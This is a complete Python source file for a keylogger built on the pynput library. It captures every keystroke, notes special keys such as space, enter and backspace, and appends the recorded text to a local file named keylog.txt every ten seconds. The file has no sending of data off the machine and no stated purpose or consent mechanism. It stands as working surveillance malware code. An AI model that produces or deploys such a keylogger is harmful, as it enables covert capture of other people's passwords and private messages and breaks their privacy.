import pynput.keyboard
import threading

log = ""

def process_key_press(key):
    global log
    try:
        
        log = log + str(key.char)
    except AttributeError:
    
        if key == pynput.keyboard.Key.space:
            log = log + " "
        elif key == pynput.keyboard.Key.enter:
            log = log + "\n"
        elif key == pynput.keyboard.Key.backspace:
        
            if len(log) > 0:
                log = log[:-1]
        else:
            
            log = log + " [" + str(key) + "] "

def report():
    global log
    if log:
        with open("keylog.txt", "a") as f:
            f.write(log)
        log = "" 
    

    timer = threading.Timer(10, report)
    timer.start()


listener = pynput.keyboard.Listener(on_press=process_key_press)
with listener:
    report() 
    listener.join()